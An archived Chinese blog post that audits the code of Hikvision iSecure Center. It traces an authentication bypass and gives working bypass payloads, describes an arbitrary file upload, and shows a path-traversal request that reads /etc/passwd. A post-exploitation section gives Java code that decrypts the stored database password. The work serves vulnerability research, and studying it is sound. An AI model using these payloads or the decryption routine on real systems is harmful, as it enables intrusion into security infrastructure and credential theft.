---
title: 海康威视综合安防 iSecure Center 代码审计
author: Bmth
blog_name: Bmth's blog
blog_url: http://www.bmth666.cn/
source_url: http://www.bmth666.cn/2023/07/31/%E6%B5%B7%E5%BA%B7%E5%A8%81%E8%A7%86%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2-iSecure-Center-%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1
published_at: '2023-07-31'
archived_at: '2026-12-29'
category: 05-code-audit
tags: []
summary: 前些日子这个洞刚出的时候几乎通杀，有幸拿到了源码，就来分析一下 代码审计权限绕过首先是一个权限绕过问题，看到配置文件 cas-client.properties 发现cas.ignore.pattern，很明显存放的就是绕过权限的路径，全局查找一下看到bic-sso-client-1.6.9.4.RELEASE.jar...
license: 版权归原作者所有
content_hash: sha256:87c2ddaca516894025f6d22049a471743a6457ae0d1a2a0d3e64b87f63775f0f
---

> **原文标题**：海康威视综合安防 iSecure Center 代码审计
> **作者 / 博客**：Bmth（[Bmth's blog](http://www.bmth666.cn/)）
> **原文链接**：<http://www.bmth666.cn/2023/07/31/%E6%B5%B7%E5%BA%B7%E5%A8%81%E8%A7%86%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2-iSecure-Center-%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1>
> **发布日期**：2023-07-31 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

前些日子这个洞刚出的时候几乎通杀，有幸拿到了源码，就来分析一下

## 代码审计

### 权限绕过

首先是一个权限绕过问题，看到配置文件 cas-client.properties

![](./images/02.webp)

发现`cas.ignore.pattern`，很明显存放的就是绕过权限的路径，全局查找一下
看到`bic-sso-client-1.6.9.4.RELEASE.jar!/com/hikvision/sso/client/config/util/CasClientConfig.class`

![](./images/03.webp)

全局查找调用`CasClientConfig.getCasClientConfig`方法的类，看到`bic-sso-client-1.6.9.4.RELEASE.jar!/org/jasig/cas/client/util/AbstractConfigurationFilter.class`的 getPropertyFromInitParams 方法

![](./images/04.webp)

那么就找下什么时候 propertyName 的值为 ignorePattern
在`bic-sso-client-1.6.9.4.RELEASE.jar!/org/jasig/cas/client/authentication/AuthenticationFilter.class`
看名字就知道是身份认证的 Filter

![](./images/05.webp)

在 initInternal 初始化的时候获取到`cas.ignore.pattern`的值 ，然后存储到 ignoreUrlPatternMatcherStrategyClass 中

看到它的 doFilter 方法，如果`this.isRequestUrlExcluded(request)`为true，直接绕过鉴权

![](./images/06.webp)

跟进 isRequestUrlExcluded 方法

![](./images/07.webp)

发现使用的是 getRequestUrl 方法获取的url路径，然后 matches 方法进行匹配
而这个方法与 Tomcat 的解析刚好会存在安全问题：
[Tomcat URL解析差异性导致的安全问题](https://xz.aliyun.com/t/7544)
[tomcat容器url解析特性研究](https://xz.aliyun.com/t/10799)

> Tomcat中的URL解析是支持嵌入`./`、`../`、`;`等特殊字符的
> 此外，getRequestURL() 和 getRequestURI() 这两个函数解析提取的URL内容是包含我们嵌入的特殊字符的，当使用不当时会存在安全问题如绕过认证

跟进发现是使用正则表达式进行匹配的

![](./images/08.webp)

如果满足正则匹配，就会绕过权限认证，最终得到如下payload

```
;.js
;.svg
;.ttf
/center/api/fileUpload/..;/
/center/api/task/..;/
```

等等方法都是可以用的，随便列举一个

![](./images/09.webp)

### 任意文件上传

没有了权限限制，就有很多操作点了，先来看到爆出的任意文件上传漏洞
`center/WEB-INF/classes/com/hikvision/center/module/faq/controller/KnowledgeController.class`

![](./images/10.webp)

调用 uploadFile 方法上传文件，并返回结果
`center/WEB-INF/classes/com/hikvision/center/module/faq/service/impl/KnowledgeServiceImpl.class`

![](./images/11.webp)

可以看到直接使用 transferTo 方法上传文件，没有任何限制，并且对文件名进行了拼接，导致可以跨目录传文件

![](./images/12.webp)

我们将文件放在 clusterMgr 目录下，就可以成功访问了

![](./images/13.webp)

### 任意文件读取

看到`center/WEB-INF/classes/com/hikvision/center/module/personmanage/controller/OrganizationController.class`

![](./images/14.webp)

这里获取GET传参fileName

![](./images/15.webp)

然后直接进行的拼接，导致可以跨越目录读文件

```
/center/api/task/..;/orgManage/v1/orgs/download?fileName=../../../../../../../etc/passwd
```

![](./images/16.webp)

## 后渗透利用

一般拿到shell了，就需要更进一步的利用

### 数据库密码解密

看到`center/WEB-INF/classes/com/hikvision/center/config/jpa/GeeQueryConfig.class`

![](./images/17.webp)

发现是使用的postgresql数据库，并且看到数据库密码是先base64解密，然后使用`Authentication.transDataDecrypt`解密的
这里`opsmgr.database.password`在`config.properties`配置文件中

![](./images/18.webp)

跟进`bic-iii-1.1.9.jar!/com/hikvision/hik/crypt/Authentication.class`

```java
public static byte[] transDataDecrypt(byte[] SData) throws CryptErrorException {
    return IIIAESUtils.transDataDecrypt(SData);
}
```

那么就看到`bic-iii-1.1.9.jar!/com/hikvision/hik/crypt/IIIAESUtils.class`

![](./images/19.webp)

解密核心是使用的`System.load`加载配置文件 Identify.dll 或者 libIdentify.so ，然后使用内部的方法进行解密
那么解密就很简单了，加载 .jar 依赖，然后调用方法即可

```java
import com.hikvision.hik.crypt.Authentication;
import sun.misc.BASE64Decoder;

public class Main {
    public static String transDataDecrypt(String data) {
        try {
            BASE64Decoder decoder = new BASE64Decoder();
            return new String(Authentication.transDataDecrypt((decoder.decodeBuffer(data))), "UTF-8");
        } catch (Exception var2) {
            var2.printStackTrace();
            return null;
        }
    }

    public static void main(String[] args) {
        String password = transDataDecrypt("EQAQAHaQSvAuuQmMvRUpfoWt4scoTMSSkftYgn9qXVDvr28p6c0wP3LXDMFTZgJEWJS+Ug==");
        System.out.println(password);
    }
}
```

最后使用天蝎连接数据库，驱动：`org.postgresql.Driver`

![](./images/20.webp)

参考工具：<https://github.com/wafinfo/Hikvision>
